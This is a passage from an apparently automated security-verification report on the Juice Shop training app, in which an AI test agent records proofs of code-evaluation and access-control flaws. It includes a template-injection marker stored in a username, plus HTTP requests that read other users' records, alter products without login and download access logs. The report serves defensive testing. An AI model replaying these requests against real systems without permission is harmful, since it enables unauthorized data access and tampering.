[…] excerpt; full record in HAR
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/profile` as code.
- **Test** — Recorded 52 HTTP responses, including responses to syntax-breaking and balanced inputs, true and false conditions.
- **Result** — Each control's freshly computed result appeared in its own answer.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /profile
Responses  baseline 302, 30 B · 200, 5112 B; crafted 302 · 200 · 500 · 302, 30 B · 200, 5138 B · 200, 5135 B

the agent said: "username is eval()'d server-side and rendered by pug; embedding marker literal plus an arithmetic expression inside #{...} should cause GET /profile to display the computed sum alongside the marker."
```

</details>

Cross-run key `routes/userprofile.ts|code-eval` · files: `evidence/T-006-exchanges.json`, `evidence/T-006-poc.har` · [test details](#details-t-006)

<a id="t-057"></a>
#### 🟨 T-057 · Eval of stored username in profile rendering — routes/userProfile.ts:65

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, confidence unavailable | 🟠 High, unchanged | CWE-95 · injection | not-reviewed | 2026-12-22 22:36 UTC | [F-057](../assessment/appsec-assessment-juice-shop-standard.html#t-057) |

**Why not confirmed:** Limit reached: the test agent's steps for this finding; raise them with --max-attempts.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 6 | `GET /profile` | account-1 | 200, 5135 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input as code.
- **Test** — Recorded 1 HTTP response.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Limit reached: the test agent's steps for this finding; raise them with --max-attempts.

Cross-run key `routes/userprofile.ts|code-eval` · files: `evidence/T-057-poc.har` · [test details](#details-t-057)

<a id="t-056"></a>
#### 🟨 T-056 · Order lines evaluated by sandboxed JS evaluator — routes/b2bOrder.ts:23

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, confidence unavailable | 🟠 High, unchanged | CWE-94 · injection | not-reviewed | 2026-12-22 22:36 UTC | [F-056](../assessment/appsec-assessment-juice-shop-standard.html#t-056) |

**Why not confirmed:** Agent stuck: it used the finding's three test plans without a proof. A new run may get further.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 3 | `POST /b2b/v2/orders` | account-1 | 500, 2955 bytes |
| 4 | `POST /b2b/v2/orders` | account-1 | 500, 2955 bytes |
| 5 | `POST /b2b/v2/orders` | account-1 | 500, 2699 bytes |
| 6 | `POST /b2b/v2/orders` | account-1 | 500, 2699 bytes |
| 7 | `POST /b2b/v2/orders` | account-1 | 500, 2987 bytes |
| 8 | `POST /b2b/v2/orders` | account-1 | 500, 2993 bytes |
| 9 | `POST /b2b/v2/orders` | account-1 | 500, 2980 bytes |
| 10 | `POST /b2b/v2/orders` | account-1 | 500, 2980 bytes |
| 11 | `POST /b2b/v2/orders` | account-1 | 500, 2955 bytes |
| 12 | `POST /b2b/v2/orders` | account-1 | 500, 2955 bytes |
| 13 | `POST /b2b/v2/orders` | account-1 | 500, 2699 bytes |
| 14 | `POST /b2b/v2/orders` | account-1 | 500, 2699 bytes |
| 15 | `POST /b2b/v2/orders` | account-1 | 500, 2987 bytes |
| 16 | `POST /b2b/v2/orders` | account-1 | 500, 2993 bytes |
| 17 | `POST /b2b/v2/orders` | account-1 | 500, 2980 bytes |
| … | 3 more in the HAR file | | |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/b2b/v2/orders` as code.
- **Test** — Recorded 18 HTTP responses, including responses to syntax-breaking and balanced inputs.
- **Result** — the controls stopped at step 25, where control 'baseline #1' got HTTP 500: the template does not form a valid statement there.
- **Verdict** — 🟡 **Undecided.** Agent stuck: it used the finding's three test plans without a proof.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /b2b/v2/orders
Responses  baseline 500, 2429 B; crafted 500

the agent said: "orderLinesData is evaluated server-side by notevil; appending the marker as a trailing JS comment keeps the arithmetic expression valid while embedding the marker in the request, proving code evaluation on attacker input."

experiment check: the controls stopped at step 25, where control 'baseline #1' got HTTP 500: the template does not form a valid statement there
```

</details>

Cross-run key `routes/b2border.ts|code-eval` · files: `evidence/T-056-poc.har` · [test details](#details-t-056)

<a id="t-082"></a>
#### 🟨 T-082 · User input evaluated in notevil sandbox on B2B orders — routes/b2bOrder.ts:23

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟡 Medium, unchanged | CWE-94 · injection | clear | 2026-12-22 22:38 UTC | [F-082](../assessment/appsec-assessment-juice-shop-standard.html#t-082) |

**Why not confirmed:** No proof: the test ran, but fresh arithmetic results were not returned in the controls' answers.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 3 | `POST /b2b/v2/orders` | account-1 | 500, 2955 bytes |
| 4 | `POST /b2b/v2/orders` | account-1 | 500, 2955 bytes |
| 5 | `POST /b2b/v2/orders` | account-1 | 500, 2699 bytes |
| 6 | `POST /b2b/v2/orders` | account-1 | 500, 2699 bytes |
| 7 | `POST /b2b/v2/orders` | account-1 | 500, 2987 bytes |
| 8 | `POST /b2b/v2/orders` | account-1 | 500, 2993 bytes |
| 9 | `POST /b2b/v2/orders` | account-1 | 500, 2980 bytes |
| 10 | `POST /b2b/v2/orders` | account-1 | 500, 2980 bytes |
| 11 | `POST /b2b/v2/orders` | account-1 | 500, 2955 bytes |
| 12 | `POST /b2b/v2/orders` | account-1 | 500, 2955 bytes |
| 13 | `POST /b2b/v2/orders` | account-1 | 500, 2699 bytes |
| 14 | `POST /b2b/v2/orders` | account-1 | 500, 2699 bytes |
| 15 | `POST /b2b/v2/orders` | account-1 | 500, 2987 bytes |
| 16 | `POST /b2b/v2/orders` | account-1 | 500, 2993 bytes |
| 17 | `POST /b2b/v2/orders` | account-1 | 500, 2980 bytes |
| … | 13 more in the HAR file | | |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/b2b/v2/orders` as code.
- **Test** — Recorded 28 HTTP responses, including responses to syntax-breaking and balanced inputs, true and false conditions.
- **Result** — fresh arithmetic results were not returned in the controls' answers.
- **Verdict** — 🟡 **Undecided.** No proof: the test ran, but fresh arithmetic results were not returned in the controls' answers.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /b2b/v2/orders
Responses  baseline 200, 106 B; crafted 500 · 500, 2433 B · 200, 106 B

the agent said: "orderLinesData is passed directly to notevil eval as a raw JS expression (not a string template); a bare arithmetic expression should evaluate successfully (200) while an invalid one errors, but the result is never reflected in the response."

experiment check: fresh arithmetic results were not returned in the controls' answers
```

</details>

Cross-run key `routes/b2border.ts|code-eval` · files: `evidence/T-082-poc.har` · [test details](#details-t-082)

### Access control

<a id="t-058"></a>
#### 🟥 T-058 · Any authenticated user can read any user record by id — server.ts:395

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report | Evidence review |
| --- | --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🟠 High, unchanged | CWE-639 · access control | clear | 2026-12-22 22:49 UTC | [F-058](../assessment/appsec-assessment-juice-shop-standard.html#t-058) | 1 open evidence issue |

**What the test showed:** Insecure direct object reference, because account-2 reads the record that account-1 already had.

- ✓ **Access shown:** account-2 got the answer of step 6, identical as compared in code (step 8).
- ✓ **Control:** without login: 401 (step 7), so the resource is not open to everyone.
- ✓ **Rule:** Only the account that owns the record may read or change it. Source: assumed by the Verifier for finding T-058; no rule was declared for the request.

Confirmed: the access violates the rule.

- **Limits:** Tested on a record account-1 already had; nothing was created.
- **Application screenshot:** none, the proof browser is unavailable.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `GET /api/Users` | account-1 | 200, 6940 bytes |
| 3 | `GET /api/Users` | account-2 | 200, 6940 bytes |
| 4 | `GET /rest/user/whoami` | account-1 | 200, 118 bytes |
| 5 | `GET /rest/user/whoami` | account-2 | 200, 121 bytes |
| **6** | `GET /api/Users/2` | account-1 | 200, 326 bytes |
| **7** | `GET /api/Users/2` | anonymous | 401, 972 bytes |
| **8** | `GET /api/Users/2` | account-2 | 200, 326 bytes |
| **9** | `GET /api/Users/3` | account-2 | 200, 300 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-058-94572e731c899db9-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: Any authenticated user's token is accepted by GET /api/Users/:id with no owner/role check, letting account-2 (whoami id 3) read account-1's full user record (id 2, jim@juice-sh.op) that it does not own. Without any credentials the same request is rejected (401), showing the control only checks for a valid JWT, not ownership.
```

**Normal request · step 6** · `GET /api/Users/2` as account-1 → 200, 326 bytes

```text
Test agent: Owner (account-1) reads its own record
```

```http
GET /api/Users/2 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":2,"username":"#{'vrfec03e72e-'+(6889+3389)}","email":"jim@juice-sh.op","role":"customer","deluxeToken":"","lastLoginIp":"","profileImage":"assets/public/images/uploads/default.svg","isActive":true,"createdAt":"2026-12-22T21:42:04.324Z","updatedAt":"2026-12-22T22:33:40.082Z","deletedAt":null}}
```

**Control · step 7** · `GET /api/Users/2` as anonymous → 401, 972 bytes

```text
Test agent: Same read without any credentials is rejected
⟦401 Unauthorized⟧: request requires only a valid JWT, not ownership
```

```http
GET /api/Users/2 HTTP/1.1

HTTP/1.1 ⟦401 Unauthorized⟧
content-type: text/html; charset=utf-8

HTTP/1.1 ⟦401 Unauthorized⟧
```

**Attack · step 8** · `GET /api/Users/2` as account-2 → 200, 326 bytes

```text
Test agent: Other account (account-2) reads account-1's record by id
⟦"email":"jim@juice-sh.op"⟧: account-1's personal data exposed to account-2
```

```http
GET /api/Users/2 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":2,"username":"#{'vrfec03e72e-'+(6889+3389)}",⟦"email":"jim@juice-sh.op"⟧,"role":"customer","deluxeToken":"","lastLoginIp":"","profileImage":"assets/public/images/uploads/default.svg","isActive":true,"createdAt":"2026-12-22T21:42:04.324Z","updatedAt":"2026-12-22T22:33:40.082Z","deletedAt":null}}
```

**Outcome · step 9** · `GET /api/Users/3` as account-2 → 200, 300 bytes

```text
Test agent: Account-2 reads its own record, confirming it is a distinct account that just accessed another's data
```

```http
GET /api/Users/3 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":3,"username":"","email":"bender@juice-sh.op","role":"customer","deluxeToken":"","lastLoginIp":"","profileImage":"assets/public/images/uploads/default.svg","isActive":true,"createdAt":"2026-12-22T21:42:04.324Z","updatedAt":"2026-12-22T21:42:04.324Z","deletedAt":null}}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/api/Users/:id` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 8 HTTP responses.
- **Result** — Another account got the owner's identical answer for a record that names the owner's user name.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /api/Users/:id

the agent said: "A non-admin token can read another user's record by id via GET /api/Users/:id, with no owner check."
```

</details>

Cross-run key `server.ts|CWE-639` · files: `evidence/T-058-94572e731c899db9-exchanges.json`, `evidence/T-058-94572e731c899db9-poc.har` · [test details](#details-t-058)

<a id="t-068"></a>
#### 🟥 T-068 · Missing authorization on generated API resources — server.ts:538

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🟠 High, unchanged | CWE-862 · access control | clear | 2026-12-22 22:53 UTC | [F-068](../assessment/appsec-assessment-juice-shop-standard.html#t-068) |

**What the test showed:** Missing authorization, because a request without login changed the record that account-1 created.

- ✓ **Access shown:** without login got the answer (step 4).
- ✓ **Rule:** The request requires a signed-in account. Source: assumed by the Verifier for finding T-068; no rule was declared for the request.

Confirmed: the access violates the rule.

- **Limits:** Tested on a resource account-1 created and a request without a login wrote to; the record with the markers stays on the target.
- **Deviation:** the owner created its own test resource with POST /api/Products, a route the assessment names for this resource outside this finding (VER-043).
- **Application screenshot:** none, the proof browser is unavailable.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **2** | `POST /api/Products` | account-1 | 201, 270 bytes |
| **3** | `GET /api/Products/57` | account-1 | 200, 270 bytes |
| **4** | `PUT /api/Products/57` | anonymous | 200, 270 bytes |
| **5** | `GET /api/Products/57` | account-1 | 200, 270 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-068-7b7ea59ebab018cc-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: An unauthenticated request changed a product's description to an attacker-chosen value, and the owner's follow-up read confirmed the change persisted, proving PUT /api/Products/:id has no authorization check.
```

**Normal request · step 2** · `POST /api/Products` as account-1 → 201, 270 bytes

```text
Test agent: Owner (account-1) creates a test product
```

```http
POST /api/Products HTTP/1.1

{"name":"vrfa288146d test product","description":"vrfa288146d923837b1","price":9.99}

HTTP/1.1 201 Created
location: /api/Products/57
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":57,"name":"vrfa288146d test product","description":"vrfa288146d923837b1","price":9.99,"updatedAt":"2026-12-22T22:52:20.221Z","createdAt":"2026-12-22T22:52:20.221Z","deluxePrice":null,"image":null,"alternateImages":null,"deletedAt":null}}
```

**Normal request · step 3** · `GET /api/Products/57` as account-1 → 200, 270 bytes

```text
Test agent: Owner reads back the product, confirming original marker
```

```http
GET /api/Products/57 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":57,"name":"vrfa288146d test product","description":"vrfa288146d923837b1","price":9.99,"deluxePrice":null,"image":null,"alternateImages":null,"createdAt":"2026-12-22T22:52:20.221Z","updatedAt":"2026-12-22T22:52:20.221Z","deletedAt":null}}
```

**Attack · step 4** · `PUT /api/Products/57` as anonymous → 200, 270 bytes

```text
Test agent: Unauthenticated PUT changes the product's description
⟦PUT /api/Products/57⟧: no Authorization header sent
⟦"description":"vrfa288146d423c245c"⟧: change accepted without credentials
```

```http
⟦PUT /api/Products/57⟧ HTTP/1.1

{"description":"vrfa288146d423c245c"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":57,"name":"vrfa288146d test product",⟦"description":"vrfa288146d423c245c"⟧,"price":9.99,"deluxePrice":null,"image":null,"alternateImages":null,"createdAt":"2026-12-22T22:52:20.221Z","updatedAt":"2026-12-22T22:52:31.631Z","deletedAt":null}}
```

**Outcome · step 5** · `GET /api/Products/57` as account-1 → 200, 270 bytes

```text
Test agent: Owner reads product again, sees the attacker's change persisted
⟦"description":"vrfa288146d423c245c"⟧: owner sees attacker-controlled value persisted
```

```http
GET /api/Products/57 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":57,"name":"vrfa288146d test product",⟦"description":"vrfa288146d423c245c"⟧,"price":9.99,"deluxePrice":null,"image":null,"alternateImages":null,"createdAt":"2026-12-22T22:52:20.221Z","updatedAt":"2026-12-22T22:52:31.631Z","deletedAt":null}}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/api/Products/:id` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 4 HTTP responses.
- **Result** — A request without a login changed a record that account-1 created; account-1's next read showed its marker.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /api/Products/:id

the agent said: "PUT /api/Products/:id lacks authorization; an unauthenticated request can modify a product created by account-1."
```

</details>

Cross-run key `server.ts|CWE-862` · files: `evidence/T-068-7b7ea59ebab018cc-exchanges.json`, `evidence/T-068-7b7ea59ebab018cc-poc.har` · [test details](#details-t-068)

<a id="t-069"></a>
#### 🟥 T-069 · Product update route lacks authentication and role check — server.ts:538

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🟠 High, unchanged | CWE-862 · access control | clear | 2026-12-22 23:00 UTC | [F-069](../assessment/appsec-assessment-juice-shop-standard.html#t-069) |

**What the test showed:** Missing authorization, because another account changed the record that account-1 created.

- ✓ **Access shown:** account-2 got the answer (step 4).
- ✓ **Rule:** Only the account that owns the record may read or change it. Source: assumed by the Verifier for finding T-069; no rule was declared for the request.

Confirmed: the access violates the rule.

- **Limits:** Tested on a resource account-1 created and another account wrote to; the record with the markers stays on the target.
- **Deviation:** the owner created its own test resource with POST /api/Products, a route the assessment names for this resource outside this finding (VER-043).
- **Application screenshot:** none, the proof browser is unavailable.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **2** | `POST /api/Products` | account-1 | 201, 278 bytes |
| **3** | `GET /api/Products/58` | account-1 | 200, 278 bytes |
| **4** | `PUT /api/Products/58` | account-2 | 200, 278 bytes |
| **5** | `GET /api/Products/58` | account-1 | 200, 278 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-069-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: The PUT /api/Products/:id route accepted a modification from account-2 to a product it did not create (account-1's product id 58), changing its name, description and price; account-1's read afterward reflects account-2's values, confirming the missing access control.
```

**Normal request · step 2** · `POST /api/Products` as account-1 → 201, 278 bytes

```text
Test agent: account-1 creates product 58 with marker value
```

```http
POST /api/Products HTTP/1.1

{"name":"vrf8b57df1fe91a317a","description":"test product vrf8b57df1fe91a317a","price":9.99}

HTTP/1.1 201 Created
location: /api/Products/58
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":58,"name":"vrf8b57df1fe91a317a","description":"test product vrf8b57df1fe91a317a","price":9.99,"updatedAt":"2026-12-22T22:59:04.349Z","createdAt":"2026-12-22T22:59:04.349Z","deluxePrice":null,"image":null,"alternateImages":null,"deletedAt":null}}
```

**Normal request · step 3** · `GET /api/Products/58` as account-1 → 200, 278 bytes

```text
Test agent: account-1 reads back its own product, confirming the marker
```

```http
GET /api/Products/58 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":58,"name":"vrf8b57df1fe91a317a","description":"test product vrf8b57df1fe91a317a","price":9.99,"deluxePrice":null,"image":null,"alternateImages":null,"createdAt":"2026-12-22T22:59:04.349Z","updatedAt":"2026-12-22T22:59:04.349Z","deletedAt":null}}
```

**Attack · step 4** · `PUT /api/Products/58` as account-2 → 200, 278 bytes

```text
Test agent: account-2 sends PUT to account-1's product with second_marker
⟦vrf8b57df1f3b4ac571⟧: attacker-supplied marker in unauthorized update
```

```http
PUT /api/Products/58 HTTP/1.1

{"name":"⟦vrf8b57df1f3b4ac571⟧","description":"test product ⟦vrf8b57df1f3b4ac571⟧","price":1.23}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":58,"name":"vrf8b57df1f3b4ac571","description":"test product vrf8b57df1f3b4ac571","price":1.23,"deluxePrice":null,"image":null,"alternateImages":null,"createdAt":"2026-12-22T22:59:04.349Z","updatedAt":"2026-12-22T22:59:14.867Z","deletedAt":null}}
```

**Outcome · step 5** · `GET /api/Products/58` as account-1 → 200, 278 bytes

```text
Test agent: account-1 reads the product again and sees account-2's values
⟦vrf8b57df1f3b4ac571⟧: owner's record now shows attacker's data
```

```http
GET /api/Products/58 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":58,"name":"⟦vrf8b57df1f3b4ac571⟧","description":"test product ⟦vrf8b57df1f3b4ac571⟧","price":1.23,"deluxePrice":null,"image":null,"alternateImages":null,"createdAt":"2026-12-22T22:59:04.349Z","updatedAt":"2026-12-22T22:59:14.867Z","deletedAt":null}}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/api/Products/:id` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 4 HTTP responses.
- **Result** — account-2 changed a record that account-1 created; account-1's next read showed account-2's marker.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /api/Products/:id

the agent said: "PUT /api/Products/:id lacks auth/role check, so another account (or unauthenticated) can modify a product created by account-1."
```

</details>

Cross-run key `server.ts|CWE-862` · files: `evidence/T-069-exchanges.json`, `evidence/T-069-poc.har` · [test details](#details-t-069)

<a id="t-109"></a>
#### 🟥 T-109 · Access logs browsable and downloadable without authentication — server.ts:306

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🟡 Medium, unchanged | CWE-552 · access control | clear | 2026-12-22 23:07 UTC | [F-109](../assessment/appsec-assessment-juice-shop-standard.html#t-109) |

**What the test showed:** Files accessible to outsiders, because without a login, GET /support/logs/access.log.2026-12-22 returns the same answer as for account-1.

- ✓ **Access shown:** without login got the answer of step 7, identical as compared in code (step 8).
- ✓ **Control:** random path next to it, without login: 404 (step 9), so the target does not answer every path alike.
- ✓ **Rule:** The request requires a signed-in account. Source: assumed by the Verifier for finding T-109; no rule was declared for the request.

Confirmed: the access violates the rule.

- **Limits:** The access comparison and its expected restriction are recorded separately.
- **Application screenshot:** none, the proof browser is unavailable.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **7** | `GET /support/logs/access.log.2026-12-22` | account-1 | 200, 28445 bytes |
| **8** | `GET /support/logs/access.log.2026-12-22` | anonymous | 200, 28445 bytes |
| **9** | `GET /support/logs/vrf71aee847dfd70a69` | anonymous | 404, 1054 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-109-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: An anonymous, unauthenticated request to /support/logs/access.log.2026-12-22 returned the exact same 200 OK response (28445 bytes) as the same request made with a valid account-1 session, proving the access log endpoint requires no authentication. A control request to a random neighboring path returned 404, showing the match was not a coincidence of routing.
```

**Normal request · step 7** · `GET /support/logs/access.log.2026-12-22` as account-1 → 200, 28445 bytes

```text
Test agent: Authenticated account-1 requests the access log file and receives it (200, 28445 bytes).
```

```http
GET /support/logs/access.log.2026-12-22 HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Attack · step 8** · `GET /support/logs/access.log.2026-12-22` as anonymous → 200, 28445 bytes

```text
Test agent: The identical request sent with no credentials at all returns the same 200 OK and the same 28445-byte body, i.e. anyone…
```

```http
GET /support/logs/access.log.2026-12-22 HTTP/1.1

HTTP/1.1 200 OK

[binary body]
```

**Control · step 9** · `GET /support/logs/vrf71aee847dfd70a69` as anonymous → 404, 1054 bytes

```text
Test agent: A random unrelated path next to the logs route returns 404, showing the log route is specifically and intentionally rea…
```

```http
GET /support/logs/vrf71aee847dfd70a69 HTTP/1.1

HTTP/1.1 404 Not Found

[body not kept: compared in code only (VER-057)]
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/support/logs/access.log.2026-12-22` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 3 HTTP responses. Request entries without a recorded response: 1.
- **Result** — Without a login the same answer as account-1, compared in code; a random path next to it: 404.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /support/logs/access.log.2026-12-22
Responses  crafted 200, 28445 B · 404, 1054 B

the agent said: "The access log file under /support/logs/:file is served without authentication; an authenticated account and an unauthenticated caller should get identical content, while a neighboring random path should not."
```

</details>

Cross-run key `server.ts|CWE-552` · files: `evidence/T-109-exchanges.json`, `evidence/T-109-poc.har` · [test details](#details-t-109)

<a id="t-133"></a>
#### 🟥 T-133 · User list readable by any authenticated user — server.ts:638

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🟡 Medium, unchanged | CWE-862 · access control | clear | 2026-12-22 23:16 UTC | [F-133](../assessment/appsec-assessment-juice-shop-standard.html#t-133) |

**What the test showed:** Missing authorization, because account-1 gets the same answer from GET /rest/user/authentication-details as the privileged account admin-1.

- ✓ **Access shown:** account-1 got the answer of step 2, identical as compared in code (step 3).
- ✓ **Control:** without login: 401 (step 5), so the resource is not open to everyone.
- ✓ **Rule:** Only a privileged account may use the function. Source: assumed by the Verifier for finding T-133; no rule was declared for the request.

Confirmed: the access violates the rule.

- **Limits:** The access comparison and its expected restriction are recorded separately.
- **Application screenshot:** none, the proof browser is unavailable.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **2** | `GET /rest/user/authentication-details` | admin-1 | 200, 8982 bytes |
| **3** | `GET /rest/user/authentication-details` | account-1 | 200, 8982 bytes |
| **4** | `GET /rest/user/authentication-details` | account-2 | 200, 8982 bytes |
| **5** | `GET /rest/user/authentication-details` | anonymous | 401, 972 bytes |
| **6** | `GET /rest/user/vrf50a2e9b3b1c4f263` | anonymous | 500, 2460 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-133-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 2, whose answer is withheld or not kept; the excerpt of step 3, whose answer is withheld or not kept; the excerpt of step 4, whose answer is withheld or not kept; the excerpt of step 5, which is not an exact quote from its recorded answer; the excerpt of step 6, whose answer is withheld or not kept; mark 1, which is not in the answer shown of step 2; mark 2, which is not in the answer shown of step 3.

```text
Test agent's account: An attacker who is merely a normal authenticated user can call GET /rest/user/authentication-details and get back the exact same response the admin account gets, exposing all users' authentication details that should be admin-only.
```

**Normal request · step 2** · `GET /rest/user/authentication-details` as admin-1 → 200, 8982 bytes

```text
Test agent: Admin account fetches the endpoint (baseline)
```

```http
GET /rest/user/authentication-details HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Attack · step 3** · `GET /rest/user/authentication-details` as account-1 → 200, 8982 bytes

```text
Test agent: Normal account-1 requests the same admin-only endpoint
```

```http
GET /rest/user/authentication-details HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Outcome · step 4** · `GET /rest/user/authentication-details` as account-2 → 200, 8982 bytes

```text
Test agent: Second normal account-2 gets the identical leaked response too
```

```http
GET /rest/user/authentication-details HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Control · step 5** · `GET /rest/user/authentication-details` as anonymous → 401, 972 bytes

```text
Test agent: Unauthenticated request is rejected, showing auth is checked at all
⟦HTTP/1.1 401 Unauthorized⟧: Endpoint enforces authentication, confirming this is an authorization flaw
```

```http
GET /rest/user/authentication-details HTTP/1.1

⟦HTTP/1.1 401 Unauthorized⟧
content-type: text/html; charset=utf-8
```

**Control · step 6** · `GET /rest/user/vrf50a2e9b3b1c4f263` as anonymous → 500, 2460 bytes

```text
Test agent: Unrelated random path returns generic 500, confirming result isn't a default fallback
```

```http
GET /rest/user/vrf50a2e9b3b1c4f263 HTTP/1.1

HTTP/1.1 500 Internal Server Error

[body not kept: compared in code only (VER-057)]
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/user/authentication-details` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 5 HTTP responses.
- **Result** — A normal account got the same answer as the privileged account.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/user/authentication-details
Responses  crafted 200, 8982 B · 401, 972 B · 500, 2460 B

the agent said: "Any authenticated normal user can call GET /rest/user/authentication-details and receive all users' records, which should be restricted to privileged/admin access only."
```

</details>

Cross-run key `server.ts|CWE-862` · files: `evidence/T-133-exchanges.json`, `evidence/T-133-poc.har` · [test details](#details-t-133)

<a id="t-003"></a>
#### 🟦 T-003 · Basket IDOR: missing ownership checks on basket routes

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-639 · access control | clear | 2026-12-22 22:44 UTC | [F-003](../assessment/appsec-assessment-juice-shop-standard.html#t-003) |

Runtime test: no result. No proof: only account-1 sent requests; the comparison with another account is missing.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 3 | `GET /rest/basket/1` | account-1 | 200, 1994 bytes |
| 5 | `POST /api/BasketItems` | account-1 | 400, 61 bytes |
| 7 | `POST /api/BasketItems` | account-1 | 401, 30 bytes |
| 8 | `POST /api/BasketItems` | account-1 | 400, 61 bytes |
| 9 | `POST /api/BasketItems` | account-1 | 400, 61 bytes |
| 10 | `POST /api/BasketItems` | account-1 | 400, 61 bytes |
